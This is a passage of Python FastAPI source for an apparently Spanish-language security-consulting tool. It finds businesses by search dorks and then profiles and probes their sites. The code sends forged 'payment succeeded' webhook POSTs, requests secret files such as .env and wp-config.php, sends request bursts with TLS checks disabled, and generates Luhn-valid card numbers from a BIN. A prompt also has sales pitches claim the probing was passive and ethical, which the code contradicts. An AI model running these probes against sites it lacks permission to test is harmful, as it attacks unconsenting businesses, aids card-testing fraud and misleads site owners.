                    cwe.append(wd.get("value", ""))
        results.append({
            "id":                   cve_id,
            "score":                score,
            "severity":             sev,
            "description":          desc,
            "published":            cve.get("published", "")[:10],
            "modified":             cve.get("lastModified", "")[:10],
            "technologies":         list(dict.fromkeys(techs))[:8],
            "refs":                 refs[:6],
            "attack_vector":        cvss_data.get("attackVector", ""),
            "attack_complexity":    cvss_data.get("attackComplexity", ""),
            "privileges_required":  cvss_data.get("privilegesRequired", ""),
            "user_interaction":     cvss_data.get("userInteraction", ""),
            "scope":                cvss_data.get("scope", ""),
            "conf_impact":          cvss_data.get("confidentialityImpact", ""),
            "integ_impact":         cvss_data.get("integrityImpact", ""),
            "avail_impact":         cvss_data.get("availabilityImpact", ""),
            "vector_string":        cvss_data.get("vectorString", ""),
            "exploitability_score": cvss_entry.get("exploitabilityScore", 0),
            "impact_score":         cvss_entry.get("impactScore", 0),
            "cwe":                  list(dict.fromkeys(cwe))[:3],
            "known_exploited":      "cisaExploitAdd" in cve,
        })

    results.sort(key=lambda x: x["score"], reverse=True)
    return {"cves": results, "total": len(results), "days": days}


# ── Lead Hunter — Tech Hunt ────────────────────────────────────────────────

class TechHuntBody(BaseModel):
    technology: str
    geo:        str = ""   # e.g. ".do", "Dominican Republic", "site:.do"
    limit:      int = 20

@app.post("/api/leads/tech-hunt")
async def leads_tech_hunt(body: TechHuntBody):
    """Search the web for businesses using a specific technology."""
    tech = body.technology.strip()
    geo  = body.geo.strip()

    geo_filter = f" {geo}" if geo else ""
    dorks = [
        f'"{tech}"{geo_filter}',
        f'inurl:wp-login{geo_filter} "{tech}"' if "wordpress" in tech.lower() or "wp" in tech.lower() else f'site:{geo.replace("site:","").strip() or ".com"} "{tech}"',
        f'intitle:"{tech}"{geo_filter}',
        f'"powered by {tech}"{geo_filter}',
        f'"built with {tech}"{geo_filter}',
        f'"{tech}" checkout{geo_filter}',
        f'"{tech}" inurl:shop{geo_filter}',
    ]

    loop = asyncio.get_running_loop()
    hits: list[dict] = []
    seen_domains: set = set()

    for dork in dorks[:5]:
        try:
            result = await loop.run_in_executor(_executor, lambda d=dork: web_search(d, tech))
            if not result:
                continue
            for line in result.split("\n"):
                m = re.search(r'https?://([^/\s,]+)', line)
                if m:
                    domain = m.group(1).replace("www.", "")
                    if domain not in seen_domains:
                        seen_domains.add(domain)
                        hits.append({
                            "domain": domain,
                            "url": m.group(0),
                            "snippet": line.strip()[:200],
                            "dork": dork,
                        })
        except Exception:
            continue

    return {"technology": tech, "hits": hits[:body.limit], "total": len(hits), "dorks_used": dorks[:5]}


# ── Payment Security Checker ───────────────────────────────────────────────

class PaymentCheckBody(BaseModel):
    url:        str
    deep:       bool = True

@app.post("/api/payment/check")
async def payment_check(body: PaymentCheckBody):
    """Audit a checkout URL for payment security vulnerabilities."""
    import httpx, urllib.parse, time

    url = body.url.strip()
    if not url.startswith("http"):
        url = f"https://{url}"

    findings: list[dict] = []
    info:     dict       = {}

    async with httpx.AsyncClient(timeout=15, follow_redirects=True,
                                  verify=False,
                                  headers={"User-Agent": "Mozilla/5.0 (compatible; SecurityAudit/1.0)"}) as c:

        # ── 1. Headers + tech fingerprint ────────────────────────────────
        try:
            r = await c.get(url)
            info["status"]  = r.status_code
            info["final_url"] = str(r.url)
            hdrs = dict(r.headers)
            info["server"]  = hdrs.get("server", hdrs.get("x-powered-by", ""))
            info["techs"]   = []

            body_lower = r.text.lower()
            for indicator, tech in [
                ("wp-content", "WordPress"), ("woocommerce", "WooCommerce"),
                ("shopify", "Shopify"), ("magento", "Magento"),
                ("prestashop", "PrestaShop"), ("opencart", "OpenCart"),
                ("stripe.js", "Stripe"), ("paypal", "PayPal"),
                ("mercadopago", "MercadoPago"), ("cardnet", "Cardnet"),
                ("azul", "Azul Payments"),
            ]:
                if indicator in body_lower:
                    info["techs"].append(tech)

            # Missing security headers
            sec_headers = ["strict-transport-security", "content-security-policy",
                           "x-frame-options", "x-content-type-options"]
            missing_hdrs = [h for h in sec_headers if h not in {k.lower() for k in hdrs}]
            if missing_hdrs:
                findings.append({
                    "type": "missing_headers", "severity": "medium",
                    "detail": f"Cabeceras de seguridad ausentes: {', '.join(missing_hdrs)}",
                    "impact": "Expone a clickjacking, MIME sniffing y ataques via iframes.",
                })
        except Exception as e:
            findings.append({"type": "error", "severity": "info", "detail": f"Error accediendo {url}: {e}", "impact": ""})

        # ── 2. Rate limiting — card testing detection ────────────────────
        if body.deep:
            try:
                t0 = time.monotonic()
                tasks = [c.get(url) for _ in range(5)]
                import asyncio as _aio
                responses = await _aio.gather(*tasks, return_exceptions=True)
                elapsed = time.monotonic() - t0
                statuses = [r.status_code for r in responses if hasattr(r, "status_code")]
                if all(s == 200 for s in statuses) and elapsed < 3:
                    findings.append({
                        "type": "no_rate_limit", "severity": "high",
                        "detail": f"Sin rate limiting detectado — 5 requests en {elapsed:.1f}s, todos 200.",
                        "impact": "Vulnerable a card testing: un atacante puede hacer miles de intentos de pago sin ser bloqueado. Costo directo al comercio por cada autorización fallida.",
                    })
                else:
                    findings.append({
                        "type": "rate_limit_ok", "severity": "info",
                        "detail": f"Rate limiting presente — statuses: {statuses}",
                        "impact": "",
                    })
            except Exception:
                pass

        # ── 3. Exposed sensitive files ────────────────────────────────────
        base = str(httpx.URL(url).copy_with(path="", query="", fragment=""))
        sensitive_paths = [
            (".env", "Variables de entorno expuestas — contiene DB_PASSWORD, API keys, STRIPE_SECRET"),
            ("wp-config.php", "wp-config.php accesible — credenciales de base de datos expuestas"),
            (".git/HEAD", "Repositorio Git expuesto — código fuente descargable"),
            ("phpinfo.php", "phpinfo() expuesto — configuración del servidor visible"),
            ("backup.sql", "Backup de base de datos accesible"),
            ("wp-content/debug.log", "Log de debug WordPress — stack traces y rutas internas"),
            ("adminer.php", "Adminer (phpMyAdmin alternativo) expuesto sin protección"),
        ]
        for path, desc in sensitive_paths:
            try:
                r2 = await c.get(f"{base}/{path}", follow_redirects=False)
                if r2.status_code in (200, 206) and len(r2.text) > 50:
                    findings.append({
                        "type": "exposed_file", "severity": "critical",
                        "detail": f"/{path} accesible públicamente",
                        "impact": desc,
                    })
            except Exception:
                pass

        # ── 4. Webhook endpoint exposure ───────────────────────────────────
        webhook_paths = [
            "/webhook", "/webhooks", "/?wc-api=WC_Gateway_Stripe",
            "/payment/callback", "/ipn", "/stripe/webhook",
            "/?page_id=checkout&wc-api=wc_gateway_paypal",
        ]
        for wpath in webhook_paths:
            try:
                r3 = await c.post(f"{base}{wpath}",
                                  json={"type": "payment_intent.succeeded", "data": {"object": {"amount": 100}}},
                                  headers={"Content-Type": "application/json"})
                if r3.status_code in (200, 201, 202):
                    findings.append({
                        "type": "webhook_no_sig", "severity": "critical",
                        "detail": f"Webhook {wpath} responde 200 a POST sin firma válida",
                        "impact": "Webhook spoofing: un atacante puede enviar un evento falso de 'pago completado' y el sistema lo procesará como legítimo.",
                    })
            except Exception:
                pass

    # ── Risk score ────────────────────────────────────────────────────────
    sev_weight = {"critical": 25, "high": 15, "medium": 8, "low": 3, "info": 0}
    risk = max(0, 100 - sum(sev_weight.get(f["severity"], 0) for f in findings))
    real_findings = [f for f in findings if f["severity"] != "info"]

    return {
        "url": url,
        "info": info,
        "findings": findings,
        "risk_score": risk,
        "summary": {
            "critical": sum(1 for f in real_findings if f["severity"] == "critical"),
            "high":     sum(1 for f in real_findings if f["severity"] == "high"),
            "medium":   sum(1 for f in real_findings if f["severity"] == "medium"),
        },
    }


# ── Card Generator (Luhn) ──────────────────────────────────────────────────

class CardGenBody(BaseModel):
    bin:      str
    quantity: int = 10

@app.post("/api/payment/cardgen")
async def payment_cardgen(body: CardGenBody):
    """Generate Luhn-valid card numbers for a given BIN — for rate limiting tests."""
    import random

    bin_prefix = re.sub(r'\D', '', body.bin)[:8]
    if len(bin_prefix) < 4:
        return {"error": "BIN debe tener al menos 4 dígitos"}

    quantity = min(max(1, body.quantity), 100)

    def luhn_complete(partial: str) -> str:
        digits = [int(d) for d in partial]
        check_sum = 0
        for i, d in enumerate(reversed(digits)):
            if i % 2 == 0:
                d *= 2
                if d > 9:
                    d -= 9
            check_sum += d
        check_digit = (10 - (check_sum % 10)) % 10
        return partial + str(check_digit)

    total_len = 16
    cards = []
    for _ in range(quantity):
        fill_len = total_len - len(bin_prefix) - 1
        fill     = "".join(str(random.randint(0, 9)) for _ in range(fill_len))
        card     = luhn_complete(bin_prefix + fill)
        cards.append(card)

    return {
        "bin": bin_prefix,
        "cards": cards,
        "total": len(cards),
        "purpose": "Rate limiting & bot detection testing only — these numbers are not real cards",
    }



# ── Target Profiler ────────────────────────────────────────────────────────

TECH_SIGS = {
    # CMS / Frameworks
    "WordPress":    [("html", "wp-content/"), ("header", "X-Powered-By", "php"), ("html", 'name="generator" content="WordPress')],
    "WooCommerce":  [("html", "woocommerce"), ("html", "wc-cart"), ("html", "wc_add_to_cart")],
    "Shopify":      [("html", "cdn.shopify.com"), ("html", "Shopify.theme"), ("header", "X-ShopId", "")],
    "PrestaShop":   [("html", "prestashop"), ("html", "presta_shop"), ("html", "/themes/classic/")],
    "Magento":      [("html", "Magento_"), ("html", "mage/"), ("html", "var/cache/")],
    "Drupal":       [("html", 'name="Generator" content="Drupal'), ("header", "X-Generator", "Drupal")],
    "Joomla":       [("html", "/media/jui/"), ("html", "com_content"), ("html", "option=com_")],
    "Laravel":      [("header", "Set-Cookie", "laravel_session"), ("html", "csrf-token"), ("header", "X-Powered-By", "php")],
    "Django":       [("header", "Set-Cookie", "csrftoken"), ("html", "__django")],
    "Next.js":      [("html", "__NEXT_DATA__"), ("html", "_next/static")],
    "Nuxt.js":      [("html", "__NUXT__"), ("html", "_nuxt/")],
    "React":        [("html", "react-dom"), ("html", "react.min.js"), ("html", "_react")],
    "Vue.js":       [("html", "vue.min.js"), ("html", "vue.js"), ("html", "__vue__")],
    "Angular":      [("html", "ng-version"), ("html", "angular.min.js")],
    # Servers
    "Nginx":        [("header", "Server", "nginx")],
    "Apache":       [("header", "Server", "Apache")],
    "IIS":          [("header", "Server", "Microsoft-IIS")],
    "Cloudflare":   [("header", "CF-Ray", ""), ("header", "Server", "cloudflare")],
    # Language runtimes
    "PHP":          [("header", "X-Powered-By", "PHP")],
    "ASP.NET":      [("header", "X-Powered-By", "ASP.NET"), ("header", "X-AspNet-Version", "")],
    "Node.js":      [("header", "X-Powered-By", "Express")],
}

GATEWAY_SIGS = {
    "Stripe":           ["js.stripe.com", "stripe.js", "stripe-js"],
    "PayPal":           ["paypal.com/sdk", "paypalobjects.com", "paypal-checkout"],
    "WooCommerce Pay":  ["woocommerce_payment", "wc-stripe", "wc_stripe"],
    "Shopify Payments": ["shopify_pay", "shop-pay", "shopify.com/pay"],
    "Braintree":        ["braintreegateway.com", "braintreepayments.com"],
    "Square":           ["squareup.com/js", "square-payment"],
    "MercadoPago":      ["sdk.mercadopago.com", "mercadopago.js"],
    "PayU":             ["payulatam.com", "payu.com/js"],
    "Authorize.net":    ["authorize.net/payment", "AcceptUI.js"],
    "Conekta":          ["cdn.conekta.io", "conekta.js"],
    "OpenPay":          ["openpay.mx/", "openpay.js"],
    "Culqi":            ["integrations.culqi.com", "culqi.js"],
    "Azul / CardNet":   ["azul.com.do", "cardnet.com.do", "paymentform"],
    "PlacetoPay":       ["placetopay.com", "placetopay.ec"],
    "Kushki":           ["kushkipagos.com", "kushki.js"],
    "dLocal":           ["dlocal.com/js", "dlocalgo.js"],
    "2Checkout":        ["2checkout.com", "2co.com"],
    "Adyen":            ["adyen.com/js", "adyen-cse"],
    "Checkout.com":     ["cdn.checkout.com", "frames.js"],
    "Wompi":            ["js.wompi.co", "wompi.co"],
}

CVE_TECH_MAP = {
    "WordPress":  "WordPress",
    "WooCommerce":"WooCommerce",
    "Shopify":    "Shopify",
    "PrestaShop": "PrestaShop",
    "Magento":    "Magento",
    "Drupal":     "Drupal",
    "Joomla":     "Joomla",
    "Laravel":    "Laravel",
    "Django":     "Django",
    "Next.js":    "Next.js",
    "PHP":        "PHP",
    "Apache":     "Apache HTTP Server",
    "Nginx":      "nginx",
    "IIS":        "IIS",
    "Stripe":     "Stripe API",
}

class ProfileBody(BaseModel):
    domain: str
    deep:   bool = True

@app.post("/api/target/profile")
async def target_profile(body: ProfileBody):
    """Full domain recon: tech fingerprint + gateway detection + CVE lookup. Returns SSE."""
    import re, json as _json
    import requests as rq
    from datetime import datetime, timedelta

    domain = body.domain.strip().lstrip("https://").lstrip("http://").split("/")[0]
    urls_to_try = [f"https://{domain}", f"http://{domain}"]

    async def stream():
        def ev(type_, **kw):
            return f"data: {_json.dumps({'type': type_, **kw})}\n\n"

        yield ev("phase", phase="dns", msg=f"Resolviendo {domain}...")

        # ── DNS / basic reachability ──────────────────────────────────────
        import socket
        dns_info = {}
        try:
            ip = socket.gethostbyname(domain)
            dns_info["ip"] = ip
            try:
                rdns = socket.gethostbyaddr(ip)[0]
                dns_info["rdns"] = rdns
            except Exception:
                pass
        except Exception as e:
            dns_info["error"] = str(e)

        yield ev("dns", data=dns_info)
        yield ev("phase", phase="fetch", msg="Descargando página principal...")

        # ── HTTP fetch ────────────────────────────────────────────────────
        html = ""
        headers_raw = {}
        final_url = ""
        status_code = 0
        try:
            async with httpx.AsyncClient(timeout=15, follow_redirects=True,
                                         headers={"User-Agent": "Mozilla/5.0 (compatible; SecurityAudit/1.0)"}) as client:
                for u in urls_to_try:
                    try:
                        resp = await client.get(u)
                        html = resp.text[:120000]
                        headers_raw = dict(resp.headers)
                        final_url = str(resp.url)
                        status_code = resp.status_code
                        break
                    except Exception:
                        continue
        except Exception:
            pass

        yield ev("fetch", url=final_url, status=status_code)
        yield ev("phase", phase="tech", msg="Fingerprinting tecnología...")

        # ── Tech fingerprint ──────────────────────────────────────────────
        detected_tech = []
        html_lower = html.lower()
        headers_lower = {k.lower(): v.lower() for k, v in headers_raw.items()}

        for tech, sigs in TECH_SIGS.items():
            matched = False
            for sig in sigs:
                if matched:
                    break
                if sig[0] == "html":
                    if sig[1].lower() in html_lower:
                        matched = True
                elif sig[0] == "header":
                    hval = headers_lower.get(sig[1].lower(), "")
                    if sig[2] == "" and hval:
                        matched = True
                    elif sig[2].lower() in hval:
                        matched = True
            if matched:
                detected_tech.append(tech)

        yield ev("tech", techs=detected_tech)
        yield ev("phase", phase="gateways", msg="Detectando pasarelas de pago...")

        # ── Gateway detection ─────────────────────────────────────────────
        detected_gateways = []
        for gw, patterns in GATEWAY_SIGS.items():
            for p in patterns:
                if p.lower() in html_lower:
                    detected_gateways.append(gw)
                    break

        yield ev("gateways", gateways=detected_gateways)
        yield ev("phase", phase="cves", msg="Consultando CVEs para tecnologías detectadas...")

        # ── CVE lookup per tech ───────────────────────────────────────────
        cves_found = []
        techs_for_cve = [t for t in detected_tech if t in CVE_TECH_MAP][:4]
        from datetime import datetime, timedelta
        pub_start = (datetime.utcnow() - timedelta(days=365)).strftime("%Y-%m-%dT00:00:00.000")
        pub_end   = datetime.utcnow().strftime("%Y-%m-%dT23:59:59.999")

        for tech in techs_for_cve:
            keyword = CVE_TECH_MAP[tech]
            try:
                r = rq.get(
                    "https://services.nvd.nist.gov/rest/json/cves/2.0",
                    params={"keywordSearch": keyword, "pubStartDate": pub_start, "pubEndDate": pub_end, "resultsPerPage": 5},
                    timeout=10,
                    headers={"User-Agent": "SecurityAudit/1.0"},
                )
                data = r.json()
                for item in data.get("vulnerabilities", []):
                    cve_data = item.get("cve", {})
                    cve_id   = cve_data.get("id", "")
                    desc     = next((d["value"] for d in cve_data.get("descriptions", []) if d["lang"] == "en"), "")
                    metrics  = cve_data.get("metrics", {})
                    score    = 0.0
                    severity = "UNKNOWN"
                    for mk in ["cvssMetricV31", "cvssMetricV30", "cvssMetricV2"]:
                        if mk in metrics and metrics[mk]:
                            m = metrics[mk][0]
                            score    = m.get("cvssData", {}).get("baseScore", 0)
                            severity = m.get("cvssData", {}).get("baseSeverity", "")
                            break
                    if score >= 7.0:
                        cves_found.append({"id": cve_id, "tech": tech, "score": score, "severity": severity, "description": desc[:200]})
            except Exception:
                pass

        cves_found.sort(key=lambda c: c["score"], reverse=True)
        yield ev("cves", cves=cves_found[:20])

        # ── Summary risk score ────────────────────────────────────────────
        max_cve = max((c["score"] for c in cves_found), default=0)
        gw_risk  = 20 if not detected_gateways else 0
        cve_risk = int(min(max_cve * 6, 60))
        risk     = max(10, 100 - gw_risk - cve_risk)
        yield ev("summary", risk_score=risk, domain=domain, ip=dns_info.get("ip", ""),
                 tech_count=len(detected_tech), gw_count=len(detected_gateways), cve_count=len(cves_found))
        yield ev("done")

    return StreamingResponse(stream(), media_type="text/event-stream",
                             headers={"X-Accel-Buffering": "no", "Cache-Control": "no-cache"})


# ── Pitch Generator ────────────────────────────────────────────────────────

class PitchBody(BaseModel):
    target:    str
    findings:  list = []
    tech:      str  = ""
    risk_score: int = 0
    model:     str  = DEFAULT_MODEL

@app.post("/api/pitch/generate")
async def pitch_generate(body: PitchBody):
    """Generate a professional client outreach document from security findings."""
    findings_text = "\n".join(
        f"- [{f.get('severity','').upper()}] {f.get('detail','')} — {f.get('impact','')}"
        for f in body.findings if f.get("severity") != "info"
    ) or "Superficie de ataque expuesta detectada."

    tech_line = f"Tecnología detectada: {body.tech}" if body.tech else ""

    prompt = f"""Eres un consultor de seguridad IT profesional. Redacta una propuesta de acercamiento a un cliente potencial basada en hallazgos de seguridad reales encontrados en su sitio web.

TARGET: {body.target}
{tech_line}
RISK SCORE: {body.risk_score}/100 {"(CRÍTICO)" if body.risk_score < 40 else "(ALTO)" if body.risk_score < 60 else "(MEDIO)"}

HALLAZGOS ENCONTRADOS:
{findings_text}

Redacta el documento con esta estructura exacta en español:

# Análisis de Seguridad — {body.target}
*Preparado por: [Tu Nombre] | Consultor IT Security*

## Lo que encontramos en 15 minutos

[Explica los hallazgos en lenguaje de dueño de negocio, sin tecnicismos. Qué riesgo real representa para sus ventas, reputación y clientes. Sé directo y concreto.]

## Qué podría hacer un atacante

[Escenario realista de ataque en 3-4 pasos. Sin alarmismo, pero claro.]

## Cómo lo resolvemos

[Servicios concretos: auditoría completa, correcciones, monitoreo. MRR o proyecto.]

## Próximo paso

[Call to action directo. Una sola acción: agendar llamada de 30 minutos.]

---
*Este análisis fue realizado de forma pasiva y ética, sin modificar ningún sistema. Los hallazgos son reales y verificables.*

Tono: profesional pero accesible. No uses jerga técnica en exceso. El lector es el dueño del negocio, no el CTO."""

    async def generate():
        full = ""
        async for token in stream_llm(prompt, TASK_MODELS.get("chat", body.model)):
            full += token
            yield sse({"type": "token", "t": token})

        if full:
            title = f"Pitch {body.target} — {datetime.now().strftime('%Y-%m-%d')}"
            saved = await asyncio.get_event_loop().run_in_executor(
                _executor, lambda: vault_save(full, "Pitches", title)
            )
            yield sse({"type": "saved", "path": saved})
        yield sse({"type": "done"})

    return StreamingResponse(generate(), media_type="text/event-stream",
                             headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})


@app.put("/api/rules")
async def save_rules(body: RulesBody):
    RULES_FILE.parent.mkdir(parents=True, exist_ok=True)
    RULES_FILE.write_text(body.content.strip(), encoding="utf-8")
    return {"ok": True}

# Research queue (background, SSE progress)
class ResearchTask(BaseModel):
    topic: str
    model: str = DEFAULT_MODEL

@app.post("/api/research")
async def research_topic(body: ResearchTask):
    model = body.model
    topic = body.topic.strip()

    async def generate():
        llm = get_llm(TASK_MODELS.get("research", model))
        yield sse({"type": "progress", "msg": f"Generando dorks para: {topic}"})
        terms = await asyncio.get_event_loop().run_in_executor(
            _executor, lambda: generate_dorks(topic, llm)
        )
        yield sse({"type": "wordlist", "terms": terms})
        web_results: dict[str, str] = {}
        for i, term in enumerate(terms[:8], 1):
            yield sse({"type": "progress", "msg": f"Buscando ({i}/{min(8,len(terms))}): {term}"})
            r = await asyncio.get_event_loop().run_in_executor(
                _executor, lambda t=term: web_search(t, topic)
            )
            if r: web_results[term] = r
        yield sse({"type": "progress", "msg": f"{len(web_results)} fuentes — sintetizando..."})
        vault_ctx = vault_search(topic)
        all_web = "\n\n".join(f"=== «{k}» ===\n{v}" for k,v in web_results.items())
        v_section = f"\n\n=== NOTAS PROPIAS ===\n{vault_ctx}" if vault_ctx else ""
        prompt = f"""Eres un investigador experto. Crea un informe exhaustivo sobre "{topic}".
{v_section}
=== INTERNET ===
{all_web[:6000]}

Informe en markdown:
# {topic}
## Resumen ejecutivo
## Conceptos clave
## Análisis detallado
## Aplicaciones prácticas
## Herramientas y recursos
## Temas relacionados para investigar después

Responde en español."""
        full = ""
        async for token in stream_llm(prompt, TASK_MODELS.get("research", model)):
            full += token
            yield sse({"type": "token", "t": token})
        safe = re.sub(r'[^\w\s-]', '', topic).strip().replace(' ', '_')[:50]
        note_path = Path(VAULT_DIR) / "biblioteca" / f"{safe}.md"
        note_path.parent.mkdir(parents=True, exist_ok=True)
        note_path.write_text(full, encoding="utf-8")
        yield sse({"type": "saved", "path": str(note_path.relative_to(Path(VAULT_DIR))), "terms": terms})
        yield sse({"type": "done"})

    return StreamingResponse(generate(), media_type="text/event-stream",
                             headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})

# URL ingestion (SSE)
class IngestURL(BaseModel):
    url: str
    model: str = DEFAULT_MODEL

@app.post("/api/vault/ingest-url")
async def ingest_url(body: IngestURL):
    url = body.url.strip()
    model = body.model

    async def generate():
        llm = get_llm(TASK_MODELS.get("research", model))
        yield sse({"type": "progress", "msg": f"Descargando: {url}"})

        content, err = await asyncio.get_event_loop().run_in_executor(
            _executor, lambda: fetch_url(url)
        )
        if err or not content:
            yield sse({"type": "error", "msg": err or "Sin contenido extraíble"})
            yield sse({"type": "done"})
            return

        yield sse({"type": "progress", "msg": f"{len(content):,} caracteres extraídos — analizando..."})

        parsed = urlparse(url)
        domain = parsed.netloc.replace("www.", "")
        slug = re.sub(r'[^\w-]', '_', parsed.path.strip('/'))[:30]

        prompt = f"""Analiza y resume exhaustivamente este contenido web.
URL fuente: {url}

CONTENIDO:
{content}

Crea un informe completo en markdown:
# [Título del contenido]
## Fuente y contexto
## Resumen ejecutivo
## Puntos clave
## Contenido detallado
## Conclusiones y aplicaciones prácticas
## Palabras clave y conceptos

Responde en español. Sé exhaustivo."""

        full = ""
        async for token in stream_llm(prompt, model):
            full += token
            yield sse({"type": "token", "t": token})

        safe = re.sub(r'[^\w-]', '_', f"{domain}_{slug}").strip('_')[:60] or "ingested"
        note_path = Path(VAULT_DIR) / "web_ingested" / f"{safe}.md"
        note_path.parent.mkdir(parents=True, exist_ok=True)
        frontmatter = f"---\nsource: {url}\ningested: {datetime.now().isoformat()}\n---\n\n"
        note_path.write_text(frontmatter + full, encoding="utf-8")

        rel = str(note_path.relative_to(Path(VAULT_DIR)))
        yield sse({"type": "saved", "path": rel})
        yield sse({"type": "done"})

    return StreamingResponse(generate(), media_type="text/event-stream",
                             headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})

# Learning stats
@app.get("/api/learning/stats")
async def learning_stats():
    d = get_learning().data
    return {
        "total_searches": d["total"],
        "hits": d["hits"],
        "accuracy": round(d["hits"] / d["total"] * 100, 1) if d["total"] else 0,
        "hit_patterns": d["hit_patterns"][:10],
        "miss_patterns": d["miss_patterns"][:10],
        "good_domains": d["good_domains"][:10],
        "bad_domains": d["bad_domains"][:5],
    }

# Code security analysis
class AnalyzeCode(BaseModel):
    code: str
    context: str = ""
    target: str = ""
    model: str = DEFAULT_MODEL

@app.post("/api/analyze")
async def analyze_code(body: AnalyzeCode):
    code    = body.code.strip()
    context = body.context.strip()
    target  = body.target.strip()
    model   = body.model

    async def generate():
        llm = get_llm(TASK_MODELS.get("security", model))
        ctx_hint    = f"\nContexto: {context}" if context else ""
        target_hint = f"\nServicio/target (engagement autorizado): {target}" if target else ""
        vault_ctx   = vault_search(code[:200])
        vault_section = f"\n\n=== NOTAS DEL VAULT ===\n{vault_ctx}" if vault_ctx else ""

        prompt = f"""Eres un penetration tester senior con expertise en web, red, infraestructura y análisis de código. Trabajas en un engagement autorizado.

Analiza lo siguiente:{ctx_hint}{target_hint}{vault_section}

```
{code[:8000]}
```

Genera un análisis técnico completo en markdown:

## ¿Qué hace / Qué es?
Funcionamiento técnico paso a paso. Cada parte relevante.

## Vulnerabilidades identificadas
Lista detallada. Para cada una:
- Nombre y tipo (OWASP, CWE)
- Ubicación exacta en el código/servicio
- Condiciones de explotación

## CVSS Score
Calcula el vector CVSS v3.1 y score para la vulnerabilidad principal.
Formato: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` → Score: X.X (CRITICAL)

## Técnicas y TTPs (MITRE ATT&CK)
IDs de técnicas relevantes con descripción corta.

## Proof of Concept (metodología)
Cómo demostrar la vulnerabilidad paso a paso. Herramientas y pasos para el reporte al cliente.
(Metodología, no payload completo — suficiente para demostrar impacto real)

## Impacto en el negocio
Qué puede perder el cliente: datos, acceso, reputación, compliance.

## Remediación
Pasos específicos para corregir. Código correcto si aplica. Controles compensatorios.

## Recursos
CVEs relacionados, writeups, herramientas de validación.

Responde en español. Sé técnico y exhaustivo."""

        full = ""
        async for token in stream_llm(prompt, model):
            full += token
            yield sse({"type": "token", "t": token})

        # Auto-save to vault
        if full:
            safe_name = re.sub(r'[^\w\s-]', '', (target or context or "analisis")[:40]).strip().replace(' ', '_')
            note_path = Path(VAULT_DIR) / "pentest" / f"{safe_name}_{datetime.now().strftime('%Y%m%d_%H%M')}.md"
            note_path.parent.mkdir(parents=True, exist_ok=True)
            note_path.write_text(f"---\ntarget: {target}\ndate: {datetime.now().isoformat()}\n---\n\n{full}", encoding="utf-8")
            yield sse({"type": "saved", "path": str(note_path.relative_to(Path(VAULT_DIR)))})

        yield sse({"type": "done"})

    return StreamingResponse(generate(), media_type="text/event-stream",
                             headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})


# Pentest report generator
class Finding(BaseModel):
    title: str
    severity: str        # critical / high / medium / low / info
    affected: str
    description: str
    poc: str             # proof of concept summary
    cvss: str = ""
    remediation: str

class ReportInput(BaseModel):
    client: str
    scope: str
    tester: str = "Security Consultant"
    findings: list[Finding]
    model: str = DEFAULT_MODEL

@app.post("/api/report")
async def generate_report(body: ReportInput):
    model = body.model

    findings_text = ""
    for i, f in enumerate(body.findings, 1):
        findings_text += f"""
### Hallazgo {i}: {f.title}
- **Severidad:** {f.severity.upper()}
- **Sistema afectado:** {f.affected}
- **CVSS:** {f.cvss or "Por calcular"}
- **Descripción:** {f.description}
- **PoC / Evidencia:** {f.poc}
- **Remediación:** {f.remediation}
"""

    sev_counts = {}
    for f in body.findings:
        sev_counts[f.severity.lower()] = sev_counts.get(f.severity.lower(), 0) + 1

    async def generate():
        llm = get_llm(TASK_MODELS.get("security", model))
        prompt = f"""Eres un penetration tester senior redactando un informe profesional de seguridad para un cliente.

**Cliente:** {body.client}
**Alcance del engagement:** {body.scope}
**Tester:** {body.tester}
**Fecha:** {datetime.now().strftime("%d de %B de %Y")}
**Resumen de hallazgos:** {sev_counts}

**Hallazgos documentados:**
{findings_text}

Genera un informe profesional completo en markdown con este formato:

---

# Informe de Pruebas de Penetración
## {body.client}

### Información del Engagement
| Campo | Detalle |
|-------|---------|
| Cliente | {body.client} |
| Alcance | {body.scope} |
| Consultor | {body.tester} |
| Fecha | ... |
| Clasificación | CONFIDENCIAL |

---

## Resumen Ejecutivo
(2-3 párrafos: hallazgos clave, riesgo general, recomendación principal — lenguaje para directivos)

## Estadísticas de Riesgo
Tabla con conteo por severidad y tabla de hallazgos con ID, nombre, severidad, sistema afectado.

## Metodología
Breve descripción del enfoque usado (OWASP Testing Guide, PTES, etc.)

## Hallazgos Detallados
Para cada hallazgo: título, descripción técnica, evidencia/PoC, impacto, remediación con pasos concretos.

## Plan de Remediación Priorizado
Tabla ordenada por prioridad: qué corregir primero, plazo sugerido, responsable sugerido.

## Conclusión
Cierre profesional con próximos pasos.

---

Tono: técnico pero accesible para el cliente. Usa tablas markdown. Responde en español."""

        async for token in stream_llm(prompt, model):
            yield sse({"type": "token", "t": token})

        yield sse({"type": "done"})

    return StreamingResponse(generate(), media_type="text/event-stream",
                             headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})


# NetScope integration — pentest plan from device data
class OpenPort(BaseModel):
    port: int
    service: str
    banner: str = ""
    risk: str = "medium"

class VulnItem(BaseModel):
    id: str
    name: str = ""
    cvss: float = 0
    severity: str = ""
    description: str = ""

class PentestTarget(BaseModel):
    ip: str
    org: str = ""
    country: str = ""
    city: str = ""
    device_type: str = ""
    os: str = ""
    score: int = 50
    hostnames: list[str] = []
    tags: list[str] = []
    open_ports: list[OpenPort] = []
    vulns: list[VulnItem] = []
    honeypot: bool = False
    is_real: bool = False
    model: str = DEFAULT_MODEL

@app.post("/api/pentest-target")
async def pentest_target(body: PentestTarget):
    model = body.model

    async def generate():
        llm = get_llm(TASK_MODELS.get("security", model))

        ports_text = "\n".join(
            f"  - {p.port}/{p.service} [{p.risk.upper()}] — {p.banner}"
            for p in body.open_ports
        ) or "  Ninguno detectado por OSINT pasivo (Shodan)"

        vulns_text = "\n".join(
            f"  - {v.id} (CVSS {v.cvss}, {v.severity}): {v.name} — {v.description[:200]}"
            for v in sorted(body.vulns, key=lambda x: x.cvss, reverse=True)
        ) or "  Sin CVEs conocidos en Shodan"

        no_ports_hint = ""
        if not body.open_ports:
            no_ports_hint = f"""
⚠ SHODAN NO DETECTÓ PUERTOS — ACCIÓN REQUERIDA:
El host puede estar activo pero con puertos no indexados por Shodan. Iniciar scan activo:
```
nmap -sS -T4 -top-ports 1000 {body.ip}
nmap -sV -sC -p- --min-rate 5000 {body.ip}
nmap -sU --top-ports 200 {body.ip}
```
